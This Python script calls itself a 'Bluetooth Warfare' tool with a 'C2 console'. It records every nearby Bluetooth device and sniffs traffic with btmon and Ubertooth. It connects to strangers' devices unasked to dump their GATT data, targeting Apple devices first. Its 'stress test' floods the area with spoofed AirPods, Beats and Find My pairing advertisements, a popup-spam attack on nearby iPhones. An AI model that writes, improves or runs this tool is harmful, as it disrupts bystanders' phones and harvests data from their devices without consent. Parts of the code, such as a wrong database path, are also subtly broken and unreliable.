import os
import sqlite3
import json
import logging
import subprocess
import signal
import sys
import select
import time
import threading
import atexit
import argparse
import shutil
from collections import deque
from datetime import datetime
from whad.ble import Central, Peripheral, Scanner
from whad.ble.profile import Characteristic
from whad.ble.profile.advdata import AdvDataFieldList, AdvManufacturerSpecificData
from whad.device import WhadDevice

# Configure logging
logging.basicConfig(level=logging.INFO, format='%(asctime)s [%(levelname)s] %(message)s')
# Silence noisy internal WHAD logs
logging.getLogger("whad").setLevel(logging.WARNING)

# Global state
mission_active = True
stress_active = False
radio_free = threading.Event()
radio_free.clear() # Starts with mission loop holding it
subprocesses = []
device_inventory = {} # mac -> DeviceEntry
inventory_lock = threading.Lock()
ble_write_lock = threading.Lock()
ble_write_queue = deque()
ble_write_last_flush = 0.0
ble_write_flush_interval = 2.0
ble_write_flush_batch = 25
radio_owner_lock = threading.Lock()
radio_owner = "mission"
cleanup_done = False

# Global Config (filled by main)
CONFIG = {
    "base_path": "/mnt/mypassport/captures/warfare",
    "whad_interface": "uart0",
    "hci_adapter": "hci0"
}

# Apple Proximity Pairing Payload (General)
APPLE_PAYLOADS = [
    bytes.fromhex("4c00070f0001000000000000000000000000000000000000"), # Airpods
    bytes.fromhex("4c00070f0001000000000000000000000000000000000001"), # Airpods Pro
    bytes.fromhex("4c00070f0001000000000000000000000000000000000002"), # Airpods Max
    bytes.fromhex("4c00070f0001000000000000000000000000000000000003"), # Beats
    bytes.fromhex("4c00070f0001000000000000000000000000000000000005"), # PowerBeats Pro
    bytes.fromhex("4c0012020003"), # Find My (generic)
    bytes.fromhex("4c0007190102030405060708090a0b0c0d0e0f10111213141516171819"), # Aggressive Pairing
]

# Blacklist of MACs that cause instability
BLACKLIST = ["dc:6e:00:46:45:8b"]

class DeviceEntry:
    def __init__(self, mac):
        self.mac = mac
        self.rssi_history = []
        self.max_history = 10
        self.crawled = False
        self.crawl_attempts = 0

    def add_rssi(self, rssi):
        self.rssi_history.append(rssi)
        if len(self.rssi_history) > self.max_history:
            self.rssi_history.pop(0)

    @property
    def avg_rssi(self):
        if not self.rssi_history: return -100
        return sum(self.rssi_history) / len(self.rssi_history)

def setup_dirs(base_path):
    for sub in ["pcaps", "gatt_dumps", "logs"]:
        os.makedirs(os.path.join(base_path, sub), exist_ok=True)

class Database:
    def __init__(self, db_path):
        self.db_path = db_path

    def __enter__(self):
        self.conn = sqlite3.connect(self.db_path)
        self.conn.execute("PRAGMA journal_mode=WAL")
        self.conn.execute("PRAGMA synchronous=NORMAL")
        self.conn.execute("PRAGMA busy_timeout=5000")
        return self.conn.cursor()

    def __exit__(self, exc_type, exc_val, exc_tb):
        if exc_type is None:
            self.conn.commit()
        else:
            self.conn.rollback()
        self.conn.close()

def init_db(db_path):
    with Database(db_path) as c:
        c.execute('''CREATE TABLE IF NOT EXISTS devices
                     (mac TEXT PRIMARY KEY, 
                      first_seen TIMESTAMP, 
                      last_seen TIMESTAMP, 
                      name TEXT, 
                      oui TEXT, 
                      rssi_avg REAL, 
                      platform TEXT, 
                      metadata TEXT,
                      raw_payload TEXT)''')
        c.execute('''CREATE TABLE IF NOT EXISTS gatt_services
                     (mac TEXT, 
                      uuid TEXT, 
                      name TEXT, 
                      data TEXT,
                      PRIMARY KEY (mac, uuid))''')
        c.execute('''CREATE TABLE IF NOT EXISTS classic_devices
                     (mac TEXT PRIMARY KEY,
                      name TEXT,
                      class_of_device TEXT,
                      sdp_xml TEXT,
                      last_seen TIMESTAMP)''')

def get_oui_vendor(mac):
    prefix = mac.replace(":", "")[:6].upper()
    common = {
        "000393": "Apple", 
        "000502": "Apple", 
        "DC6E00": "Govee",
        "001A7D": "Sony",
        "E4E0C5": "OnePlus"
    }
    return common.get(prefix, "Unknown")

def set_radio_owner(owner):
    global radio_owner
    with radio_owner_lock:
        radio_owner = owner

def get_radio_owner():
    with radio_owner_lock:
        return radio_owner

def iter_ad_structures(raw_hex):
    try:
        payload = bytes.fromhex(raw_hex)
    except ValueError:
        return []

    records = []
    idx = 0
    while idx < len(payload):
        length = payload[idx]
        if length == 0:
            break
        end = idx + 1 + length
        if end > len(payload):
            break
        ad_type = payload[idx + 1]
        data = payload[idx + 2:end]
        records.append((ad_type, data))
        idx = end
    return records

def detect_platform(raw_payload):
    raw_payload = raw_payload.lower()
    for ad_type, data in iter_ad_structures(raw_payload):
        if ad_type == 0xFF and data.startswith(b"\x4c\x00"):
            return "Apple"
        if ad_type == 0x16 and data.startswith(b"\x09\x00\x01\x06"):
            return "Microsoft (Swift Pair)"
        if ad_type == 0x16 and data.startswith(b"\x2c\xfe"):
            return "Google (Fast Pair)"
        if ad_type == 0xFF and data.startswith(b"\x00\x00"):
            return "AltBeacon"
    if "4c00" in raw_payload:
        return "Apple"
    if "06000109" in raw_payload:
        return "Microsoft (Swift Pair)"
    if "fe2c" in raw_payload:
        return "Google (Fast Pair)"
    if "ff0000" in raw_payload:
        return "AltBeacon"
    return "Generic"

def parse_apple_data(raw_hex):
    data = {"platform": "Apple"}
    type_map = {
        "02": "iBeacon",
        "05": "AirDrop",
        "07": "Proximity Pairing",
        "09": "AirPlay",
        "10": "Continuity/Handoff",
        "12": "Find My",
        "16": "MagSafe"
    }

    for ad_type, payload in iter_ad_structures(raw_hex):
        if ad_type != 0xFF or not payload.startswith(b"\x4c\x00"):
            continue
        if len(payload) < 3:
            return data
        subtype = payload[2:3].hex()
        data["type"] = type_map.get(subtype, f"Unknown ({subtype})")
        return data

    idx = raw_hex.find("4c00")
    if idx == -1:
        return None

    apple_payload = raw_hex[idx:]
    subtype = apple_payload[4:6]
    data["type"] = type_map.get(subtype, f"Unknown ({subtype})")
    return data

def flush_ble_queue(db_path, force=False):
    global ble_write_last_flush
    now = time.time()
    with ble_write_lock:
        if not ble_write_queue:
            return
        if not force and len(ble_write_queue) < ble_write_flush_batch and (now - ble_write_last_flush) < ble_write_flush_interval:
            return
        pending = list(ble_write_queue)
        ble_write_queue.clear()

    try:
        with Database(db_path) as c:
            c.executemany('''INSERT INTO devices (mac, first_seen, last_seen, name, oui, rssi_avg, platform, metadata, raw_payload)
                             VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
                             ON CONFLICT(mac) DO UPDATE SET 
                             last_seen=excluded.last_seen, 
                             rssi_avg=excluded.rssi_avg,
                             metadata=COALESCE(excluded.metadata, devices.metadata),
                             raw_payload=excluded.raw_payload''', pending)
        ble_write_last_flush = now
    except Exception as e:
        logging.warning(f"[!] BLE write flush failed, re-queueing {len(pending)} rows: {e}")
        with ble_write_lock:
            for row in reversed(pending):
                ble_write_queue.appendleft(row)

def queue_ble_record(db_path, row):
    with ble_write_lock:
        ble_write_queue.append(row)
    flush_ble_queue(db_path)

def persist_gatt_services(db_path, mac, services):
    try:
        with Database(db_path) as c:
            for service in services:
                c.execute('''INSERT INTO gatt_services (mac, uuid, name, data)
                             VALUES (?, ?, ?, ?)
                             ON CONFLICT(mac, uuid) DO UPDATE SET
                             name=excluded.name,
                             data=excluded.data''',
                          (mac, service["uuid"], None, json.dumps(service, indent=2)))
    except Exception as e:
        logging.warning(f"[!] Failed to persist GATT services for {mac}: {e}")

def crawl_gatt(mac, base_path, retries=2):
    device = None
    time.sleep(1) # Extra buffer for hardware
    try:
        interface = CONFIG["whad_interface"]
        device = WhadDevice.create(interface)
        central = Central(device)
        
        for attempt in range(retries + 1):
            try:
                logging.info(f"[*] Connecting to {mac} for AGGRESSIVE GATT crawl (Attempt {attempt+1}/{retries+1})...")
                # Hardware cool-down before connection
                time.sleep(1)
                conn = central.connect(mac, random=True)
                if conn:
                    conn.discover()
                    services = []
                    for service in conn.services():
                        s_data = {"uuid": str(service.uuid), "chars": []}
                        for char in service.characteristics():
                            c_data = {
                                "uuid": str(char.uuid),
                                "properties": str(char.properties),
                                "handle": char.handle,
                                "value": None,
                                "descriptors": []
                            }
                            # FIX: Use bitwise flag check for WHAD 1.2.x
                            if char.properties & Characteristic.READ:
                                try:
                                    val = char.read()
                                    c_data["value"] = val.hex() if val else None
                                except Exception as e:
                                    logging.debug(f"  [!] Read failed for {char.uuid}: {e}")

                            try:
                                for desc in char.descriptors():
                                    d_val = None
                                    try: d_val = desc.read()
                                    except: pass
                                    c_data["descriptors"].append({
                                        "uuid": str(desc.uuid),
                                        "handle": desc.handle,
                                        "value": d_val.hex() if d_val else None
                                    })
                            except Exception as e:
                                logging.debug(f"  [!] Descriptor discovery failed for {char.uuid}: {e}")
                            s_data["chars"].append(c_data)
                        services.append(s_data)
                    
                    dump_file = os.path.join(base_path, "gatt_dumps", f"{mac.replace(':','')}.json")
                    with open(dump_file, 'w') as f:
                        json.dump(services, f, indent=2)
                    persist_gatt_services(CONFIG["base_path"], mac, services)
                    
                    logging.info(f"[+] DEEP GATT crawl complete for {mac}. Data saved to {dump_file}")
                    conn.disconnect()
                    return True
                else:
                    logging.warning(f"[-] Connection failed for GATT crawl of {mac}")
            except AttributeError as ae:
                if "'NoneType' object has no attribute 'smp'" in str(ae):
                    logging.warning(f"[!] WHAD/SMP Race condition detected for {mac}. Retrying...")
                else:
                    logging.warning(f"[!] Connection attempt {attempt+1} failed for {mac}: {ae}")
            except Exception as e:
                logging.warning(f"[!] Connection attempt {attempt+1} failed for {mac}: {e}")
            
            if attempt < retries:
                time.sleep(2)
    except Exception as e:
        logging.error(f"[!] GATT Crawl Initialization Failed for {mac}: {e}")
    finally:
        if device: 
            try: device.close()
            except: pass
        time.sleep(1) # Ensure release before loop re-acquires
    return False

def scan_classic(retries=1):
    adapter = CONFIG["hci_adapter"]
    for attempt in range(retries + 1):
        try:
            logging.info(f"[*] Starting Classic Bluetooth inquiry ({adapter})... (Attempt {attempt+1})")
            # Use bluetoothctl for more reliable scanning on modern systems
            subprocess.run(["sudo", "bluetoothctl", "scan", "on"], timeout=10, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try:
                output = subprocess.check_output(["sudo", "bluetoothctl", "devices"], timeout=5).decode()
            finally:
                subprocess.run(["sudo", "bluetoothctl", "scan", "off"], timeout=10, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            
            devices = []
            for line in output.splitlines():
                if "Device" in line:
                    parts = line.split(maxsplit=2)
                    if len(parts) >= 3:
                        devices.append({"mac": parts[1], "name": parts[2].strip()})
            return devices
        except subprocess.TimeoutExpired:
            logging.warning(f"[!] Classic Scan Timed Out ({adapter}). Resetting adapter...")
            reset_radio(adapter)
            time.sleep(2)
        except Exception as e:
            logging.error(f"[!] Classic Scan Failed: {e}")
            if attempt < retries:
                time.sleep(2)
    return []

def crawl_sdp(mac):
    try:
        logging.info(f"[*] Fetching SDP records for {mac}...")
        output = subprocess.check_output(["sudo", "sdptool", "browse", "--xml", mac], timeout=20).decode()
        return output
    except Exception as e:
        logging.error(f"[!] SDP Crawl Failed for {mac}: {e}")
        return None

def start_subprocess(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL):
    """Start a subprocess and track it."""
    try:
        log_handle = None
        p = subprocess.Popen(cmd, stdout=stdout, stderr=stderr, preexec_fn=os.setsid)
        p._log_handle = log_handle
        subprocesses.append(p)
        return p
    except Exception as e:
        logging.error(f"[!] Failed to start subprocess {' '.join(cmd)}: {e}")
        return None

def start_logged_subprocess(cmd, log_path):
    try:
        log_handle = open(log_path, "a", buffering=1)
        p = subprocess.Popen(cmd, stdout=log_handle, stderr=subprocess.STDOUT, preexec_fn=os.setsid)
        p._log_handle = log_handle
        subprocesses.append(p)
        return p
    except Exception as e:
        logging.error(f"[!] Failed to start subprocess {' '.join(cmd)}: {e}")
        try:
            log_handle.close()
        except Exception:
            pass
        return None

def close_subprocess_handle(p):
    handle = getattr(p, "_log_handle", None)
    if handle:
        try:
            handle.close()
        except Exception:
            pass

def cleanup():
    global mission_active, cleanup_done
    if cleanup_done:
        return
    cleanup_done = True
    mission_active = False
    flush_ble_queue(CONFIG["base_path"], force=True)
    logging.info("[*] Cleaning up background processes...")
    
    for p in subprocesses:
        if p.poll() is None:
            try:
                logging.debug(f"Terminating PID {p.pid}...")
                os.killpg(os.getpgid(p.pid), signal.SIGTERM)
                p.wait(timeout=2)
            except:
                try:
                    os.killpg(os.getpgid(p.pid), signal.SIGKILL)
                except: pass
        close_subprocess_handle(p)
    for p in subprocesses:
        close_subprocess_handle(p)
    
    logging.info("[*] Cleanup complete.")

def run_hci_monitor(base_path):
    adapter = CONFIG["hci_adapter"]
    pcap_path = os.path.join(base_path, "pcaps", f"{adapter}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pcap")
    log_path = os.path.join(base_path, "logs", f"btmon_{adapter}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
    logging.info(f"[*] Starting btmon monitor ({adapter}) -> {pcap_path} | log -> {log_path}")
    return start_logged_subprocess(["sudo", "btmon", "-i", adapter, "-w", pcap_path], log_path)

def run_ubertooth_sniff(base_path):
    pcap_path = os.path.join(base_path, "pcaps", f"ubertooth_{datetime.now().strftime('%Y%m%d_%H%M%S')}.pcapng")
    log_path = os.path.join(base_path, "logs", f"ubertooth_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log")
    logging.info(f"[*] Starting Ubertooth sniffer -> {pcap_path} | log -> {log_path}")
    return start_logged_subprocess(["sudo", "ubertooth-btle", "-f", "-r", pcap_path], log_path)

def stress_test_worker():
    global stress_active
    logging.info("[*] Waiting for radio to be released...")
    # Wait up to 5 seconds for mission loop to yield
    if not radio_free.wait(timeout=5):
        logging.error("[!] Failed to acquire radio for stress test.")
        stress_active = False
        return

    logging.info("[!!!] ENGAGING APPLE STRESS TEST...")
    set_radio_owner("stress")
    device = None
    try:
        interface = CONFIG["whad_interface"]
        device = WhadDevice.create(interface)
        periph = Peripheral(device)
        while stress_active:
            for p in APPLE_PAYLOADS:
                if not stress_active: break
                try:
                    adv_data = AdvDataFieldList()
                    adv_data.add(AdvManufacturerSpecificData(p))
                    periph.set_adv_data(adv_data)
                    periph.start_advertising()
                    time.sleep(0.05)
                    periph.stop_advertising()
                except Exception as e:
                    logging.debug(f"Stress cycle error: {e}")
    except Exception as e:
        logging.error(f"Stress test failed: {e}")
    finally:
        if device: device.close()
        set_radio_owner("mission")
        logging.info("[*] Stress test stopped.")

def handle_commands(base_path, db_path):
    global stress_active
    print("\n--- Bluetooth Warfare C2 Console ---")
    print("Type 'help' for a list of commands.")
    
    while mission_active:
        if select.select([sys.stdin], [], [], 1)[0]:
            cmd = sys.stdin.readline().strip().lower()
            if not cmd: continue
            
            if cmd == "help":
                print("\nAvailable Commands:")
                print("  status  - Show current mission status and stats")
                print("  list    - List top 20 discovered devices by RSSI")
                print("  stress  - Start Apple proximity pairing stress test")
                print("  stop    - Stop the stress test")
                print("  reset   - Reset the Bluetooth adapters")
                print("  exit    - Terminate the mission and exit")
            elif cmd == "exit":
                logging.info("[*] Exit command received.")
                request_shutdown("command")
                os.kill(os.getpid(), signal.SIGTERM)
            elif cmd == "status":
                with inventory_lock:
                    active_cnt = len([d for d in device_inventory.values() if d.avg_rssi > -80])
                    print(f"\n[STATUS] Total Devices: {len(device_inventory)} | Active (>-80dBm): {active_cnt}")
                
                with Database(db_path) as c:
                    c.execute("SELECT COUNT(*) FROM devices")
                    ble_cnt = c.fetchone()[0]
                    c.execute("SELECT COUNT(*) FROM classic_devices")
                    cl_cnt = c.fetchone()[0]
                
                # Disk usage
                try:
                    usage = shutil.disk_usage(base_path)
                    free_gb = usage.free / (1024**3)
                    print(f"[DISK] Path: {base_path} | Free: {free_gb:.1f} GB")
                except: pass
                
                print(f"[DB] BLE: {ble_cnt} | Classic: {cl_cnt}")
                print(f"[RADIO] Owner: {get_radio_owner()} | Subprocesses: {sum(1 for p in subprocesses if p.poll() is None)}")
                print(f"[STRESS] Active: {stress_active}")
            elif cmd == "list":
                with inventory_lock:
                    print(f"\n[INVENTORY] Top 20 Devices (by RSSI):")
                    sorted_devices = sorted(device_inventory.values(), key=lambda x: x.avg_rssi, reverse=True)
                    for d in sorted_devices[:20]:
                        vendor = get_oui_vendor(d.mac)
                        print(f"  {d.mac} | {d.avg_rssi:5.1f} dBm | {vendor:8} | Crawled: {d.crawled}")
            elif cmd == "stress":
                if not stress_active:
                    stress_active = True
                    threading.Thread(target=stress_test_worker, daemon=True).start()
                else:
                    print("Stress test already running.")
            elif cmd == "stop":
                stress_active = False
                print("Stopping stress test...")
            elif cmd == "reset":
                reset_radio(CONFIG["whad_interface"])
                reset_radio(CONFIG["hci_adapter"])
            else:
                print(f"Unknown command: {cmd}. Type 'help' for assistance.")

def reset_radio(adapter):
    """Attempt to reset a hung Bluetooth radio and enable discovery."""
    try:
        if adapter == CONFIG["whad_interface"]:
            logging.info(f"[*] Resetting WHAD adapter ({adapter})...")
            subprocess.run(["whadup", adapter], check=False)
        else:
            logging.info(f"[*] Resetting radio {adapter} and setting piscan...")
            subprocess.run(["sudo", "hciconfig", adapter, "reset"], check=False)
            subprocess.run(["sudo", "hciconfig", adapter, "piscan"], check=False)
    except Exception as e:
        logging.error(f"[!] Radio reset failed for {adapter}: {e}")

def request_shutdown(reason=None):
    global mission_active, stress_active
    mission_active = False
    stress_active = False
    radio_free.set()
    if reason:
        logging.info(f"[*] Shutdown requested ({reason}).")
    else:
        logging.info("[*] Shutdown requested.")

def watchdog_check(base_path):
    """
    Check if background processes are alive; restart if dead.
    Tracks and restarts critical monitors (btmon, ubertooth-btle).
    """
    global subprocesses
    active_p = []
    for p in subprocesses:
        if p.poll() is not None:
            # Process died
            cmd = p.args
            logging.warning(f"[!] Subprocess died (RC={p.returncode}): {' '.join(cmd)}. Restarting...")
            close_subprocess_handle(p)
            if "btmon" in cmd:
                new_p = run_hci_monitor(base_path)
                if new_p: active_p.append(new_p)
            elif "ubertooth-btle" in cmd:
                new_p = run_ubertooth_sniff(base_path)
                if new_p: active_p.append(new_p)
        else:
            active_p.append(p)
    subprocesses = active_p

def mission_loop(base_path, db_path):
    global mission_active
    logging.info("[*] Entering MISSION LOOP...")
    
    device = None
    try:
        interface = CONFIG["whad_interface"]
        device = WhadDevice.create(interface)
        scanner = Scanner(device)
        set_radio_owner("mission")
        
        last_classic_scan = 0
        classic_interval = 60
        last_watchdog = 0
        watchdog_interval = 30
        
        while mission_active:
            # Ensure device and scanner are active
            if device is None or scanner is None:
                try:
                    device = WhadDevice.create(interface)
                    scanner = Scanner(device)
                except Exception as e:
                    logging.error(f"Failed to (re)initialize WHAD device: {e}")
                    time.sleep(5)
                    continue

            # 0. Check for Stress Test Interruption
            if stress_active:
                logging.info("[*] Recon loop yielding radio for Stress Test...")
                try:
                    device.close()
                except: pass
                device = None
                scanner = None
                set_radio_owner("stress")
                radio_free.set()
                while stress_active and mission_active:
                    time.sleep(0.5)
                radio_free.clear()
                set_radio_owner("mission")
                logging.info("[*] Resuming Recon loop...")
                continue # Re-init device at top of loop

            # 1. Process BLE Adverts
            try:
                # Use discover_devices with a timeout to allow other loop tasks to run
                for advert in scanner.discover_devices(timeout=5.0, updates=True):
                    mac = advert.address
                    rssi = advert.rssi
                    with inventory_lock:
                        if mac not in device_inventory:
                            device_inventory[mac] = DeviceEntry(mac)
                            logging.info(f"[+] New BLE Device: {mac} (RSSI: {rssi})")
                        entry = device_inventory[mac]
                        entry.add_rssi(rssi)
                    
                    with Database(db_path) as c:
                        raw_payload = ""
                        try:
                            raw_payload = advert.adv_records.to_bytes().hex()
                        except: pass
                        
                        platform = detect_platform(raw_payload)
                        vendor = get_oui_vendor(mac)
                        metadata = None
                        if platform == "Apple":
                            apple_data = parse_apple_data(raw_payload)
                            if apple_data:
                                metadata = json.dumps(apple_data)
                        
                        now_iso = datetime.now().isoformat()
                        c.execute('''INSERT INTO devices (mac, first_seen, last_seen, name, oui, rssi_avg, platform, metadata, raw_payload)
                                     VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
                                     ON CONFLICT(mac) DO UPDATE SET 
                                     last_seen=excluded.last_seen, 
                                     rssi_avg=excluded.rssi_avg,
                                     metadata=COALESCE(excluded.metadata, devices.metadata),
                                     raw_payload=excluded.raw_payload''',
                              (mac, now_iso, now_iso, advert.name, vendor, entry.avg_rssi, platform, metadata, raw_payload))
                        queue_ble_record(db_path, (mac, now_iso, now_iso, advert.name, vendor, entry.avg_rssi, platform, metadata, raw_payload))
            except Exception as e:
                logging.error(f"Scanner error: {e}")
                if "timeout" in str(e).lower() or "answer to a command" in str(e).lower():
                    logging.warning("[!] Scanner timeout detected, resetting device...")
                    try: device.close()
                    except: pass
                    device = None
                    scanner = None
                    continue

            # 2. Watchdog
            if time.time() - last_watchdog > watchdog_interval:
                watchdog_check(base_path)
                last_watchdog = time.time()

            # 3. Trigger Classic Scan
            if time.time() - last_classic_scan > classic_interval:
                classic_devs = scan_classic()
                with Database(db_path) as c:
                    for cd in classic_devs:
                        logging.info(f"[+] Classic Device Found: {cd['mac']} ({cd['name']})")
                        sdp_xml = crawl_sdp(cd['mac'])
                        now_iso = datetime.now().isoformat()
                        c.execute('''INSERT INTO classic_devices (mac, name, sdp_xml, last_seen)
                                     VALUES (?, ?, ?, ?)
                                     ON CONFLICT(mac) DO UPDATE SET 
                                     last_seen=excluded.last_seen,
                                     sdp_xml=excluded.sdp_xml''',
                                  (cd['mac'], cd['name'], sdp_xml, now_iso))
                last_classic_scan = time.time()

            with inventory_lock:
                # Prioritize: Not crawled AND RSSI > -75 AND attempts < 3 AND not blacklisted
                # Secondary Priority: Apple devices, then others
                targets = [d for d in device_inventory.values() if not d.crawled and d.crawl_attempts < 3 and d.avg_rssi > -75 and d.mac not in BLACKLIST]
                if targets:
                    # Sort by platform (Apple first) then by RSSI
                    target = sorted(targets, 
                                    key=lambda x: (1 if get_oui_vendor(x.mac) == "Apple" else 0, x.avg_rssi), 
                                    reverse=True)[0]
                    
                    target.crawl_attempts += 1
                    try:
                        device.close()
                    except: pass
                    device = None
                    scanner = None
                    time.sleep(2) # Give hardware a breather
                    
                    if crawl_gatt(target.mac, base_path):
                        target.crawled = True
                    # Device will be re-initialized at top of loop
            flush_ble_queue(db_path)
            time.sleep(1)
    except Exception as e:
        logging.error(f"Mission Loop Error: {e}")
    finally:
        flush_ble_queue(db_path, force=True)
        if device: device.close()

def main():
    parser = argparse.ArgumentParser(description="Bluetooth Warfare Script (WHAD-powered)")
    parser.add_argument("--path", default="/mnt/mypassport/captures/warfare", help="Base path for captures and logs")
    parser.add_argument("--interface", default="uart0", help="WHAD interface (e.g., uart0, /dev/ttyACM0)")
    parser.add_argument("--hci", default="hci0", help="HCI adapter for Classic scans (e.g., hci0)")
    args = parser.parse_args()

    # Set process group so we can kill all children easily
    try:
        os.setpgrp()
    except:
        pass
        
    CONFIG["base_path"] = args.path
    CONFIG["whad_interface"] = args.interface
    CONFIG["hci_adapter"] = args.hci
    
    DB_PATH = os.path.join(CONFIG["base_path"], "warfare.db")
    
    # Ensure capture path is accessible
    if not os.path.exists(CONFIG["base_path"]):
        try:
            os.makedirs(CONFIG["base_path"], exist_ok=True)
        except Exception as e:
            logging.error(f"[!] Cannot create base path {CONFIG['base_path']}: {e}")
            sys.exit(1)
        
    setup_dirs(CONFIG["base_path"])
    
    if not os.access(CONFIG["base_path"], os.W_OK):
        logging.error(f"[!] Cannot write to {CONFIG['base_path']}. Check permissions.")
        sys.exit(1)

    init_db(DB_PATH)
    logging.info(f"[*] Data saving to: {CONFIG['base_path']}")
    logging.info(f"[*] WHAD Interface: {CONFIG['whad_interface']} | HCI Adapter: {CONFIG['hci_adapter']}")
    
    atexit.register(cleanup)
    def handle_shutdown(signum, frame):
        request_shutdown(f"signal {signum}")
        raise SystemExit(0)
    signal.signal(signal.SIGINT, handle_shutdown)
    signal.signal(signal.SIGTERM, handle_shutdown)
    
    # Start background monitors
    run_hci_monitor(CONFIG["base_path"])
    run_ubertooth_sniff(CONFIG["base_path"])
    
    # Start C2 interface in separate thread
    threading.Thread(target=handle_commands, args=(CONFIG["base_path"], DB_PATH), daemon=True).start()
    
    # Start main mission loop
    try:
        mission_loop(CONFIG["base_path"], DB_PATH)
    except KeyboardInterrupt:
        sys.exit(0)
    except Exception as e:
        logging.critical(f"FATAL ERROR: {e}")
    finally:
        cleanup()
        print("\n[*] Mission Terminated.")

if __name__ == "__main__":
    main()
